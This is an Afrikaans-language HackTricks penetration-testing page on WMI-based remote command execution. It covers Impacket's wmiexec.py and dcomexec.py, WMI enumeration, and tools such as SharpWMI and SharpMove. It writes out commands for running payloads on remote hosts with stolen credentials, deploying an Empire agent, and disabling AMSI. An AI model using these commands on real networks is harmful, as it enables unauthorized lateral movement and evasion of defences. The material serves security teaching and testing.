# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Hoe dit werk, verduidelik

Prosesse kan met behulp van WMI begin word op gashere waarvoor die gebruikersnaam en óf die wagwoord óf die hash bekend is. Wmiexec voer opdragte met WMI uit en bied ’n semi-interaktiewe shell-ervaring.

**dcomexec.py:** Deur verskillende DCOM-eindpunte te gebruik, bied hierdie skrip ’n semi-interaktiewe shell soortgelyk aan `wmiexec.py`. Die gekose `-object` waarde kies die eindpunt; ondersteunde objekte sluit in `MMC20.Application`, `ShellWindows`, en `ShellBrowserWindow`, met laasgenoemde wat die Shell Browser Window-tegniek bied wat in die oorspronklike deurloop uitgelig word.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Herwinning van Impacket WMI-uitvoer

`wmiexec.py` oproepe `Win32_Process.Create` oor DCOM/WMI onder die verskafde administrateurrekening. By verstek herlei dit stdout en stderr na ’n tydelike lêer waarvan die naam begin met `__` gevolg deur 'n tydstempel in die teiken se `ADMIN$` share, lees dit oor SMB en vee dit dan uit. Om die uitvoer te herwin, is DCOM-toegang dus nodig, asook ’n gedeelde vouer waarin die afgeleë proses kan skryf en wat oor SMB gelees kan word. Die `-share` opsie kies ’n ander uitsetdeling; `-nooutput` word uitgevoer sonder om ’n SMB-verbinding te skep of uitvoer te herwin.<sup>[[4]](#references)</sup>

’n Waargenome `__` lêer in `ADMIN$` kan dus ’n tydelike artefak van die opdragresultaat wees eerder as ’n uitvoerbare lêer wat vooraf geplaas is.<sup>[[4]](#references)[[5]](#references)</sup> Die aangemelde geval het afsonderlik [Windows-registerwaardes vir voorbereiding en terugstuur gebruik](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) vir opdragte wat deur DCOM/CIM uitgevoer word; dit is nie `wmiexec.py`se verstek-SMB-uitvoerpad.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI-grondbeginsels

### <span class="translation-source-anchor" id="namespace"></span>Naamruimte

WMI se houer op die hoogste vlak is \root en is gestruktureer as ’n gidsagtige hiërargie. Daaronder word bykomende gidse, bekend as naamruimtes, georganiseer.<sup>[[1]](#references)</sup>
Opdragte om naamruimtes te lys:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Klasse binne ’n naamruimte kan soos volg gelys word:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Klasse**

Om die naam van ’n WMI-klas, soos win32_process, en die naamruimte waarin dit voorkom te ken, is noodsaaklik vir enige WMI-bewerking.
Opdragte om klasse te lys wat met `win32` begin:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Aanroeping van 'n klas:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Metodes

Metodes, wat een of meer uitvoerbare funksies van WMI-klasse is, kan uitgevoer word.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI-opsomming

### <span class="translation-source-anchor" id="wmi-service-status"></span>Status van die WMI-diens

Opdragte om te verifieer of die WMI-diens werk:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Stelsel- en prosesinligting

Die insameling van stelsel- en prosesinligting deur middel van WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Vir aanvallers is WMI ’n kragtige hulpmiddel om sensitiewe data oor stelsels of domeine te inventariseer.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Afstandnavrae aan WMI vir spesifieke inligting, soos plaaslike administrateurs of aangemelde gebruikers, is moontlik deur opdragte sorgvuldig saam te stel.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Handmatige WMI-afstandnavrae**

Plaaslike administrateurs op 'n afgeleë masjien en aangemelde gebruikers kan onopvallend deur spesifieke WMI-navrae geïdentifiseer word. `wmic` ondersteun ook die lees van 'n tekslêer om opdragte gelyktydig op verskeie nodusse uit te voer.<sup>[[1]](#references)</sup>

Om 'n proses op afstand via WMI uit te voer, soos om 'n Empire-agent te ontplooi, word die volgende opdragstruktuur gebruik. Suksesvolle uitvoering word deur 'n terugkeerwaarde van "0" aangedui:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Hierdie proses illustreer WMI se vermoë om op afstand uit te voer en stelsels te enumereer, en beklemtoon die nut daarvan vir sowel stelseladministrasie as penetrasietoetsing.

## <span class="translation-source-anchor" id="automatic-tools"></span>Outomatiese gereedskap

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Jy kan ook **Impacket se `wmiexec`** gebruik.


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Gebruik van aanmeldbesonderhede om beheer oor Windows-rekenaars te verkry - Deel 3 (WMI en WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Beginnersgids tot die Impacket-gereedskapstel, Deel 1 – Hacking Articles (Internetargief)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM tref Europese skole](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
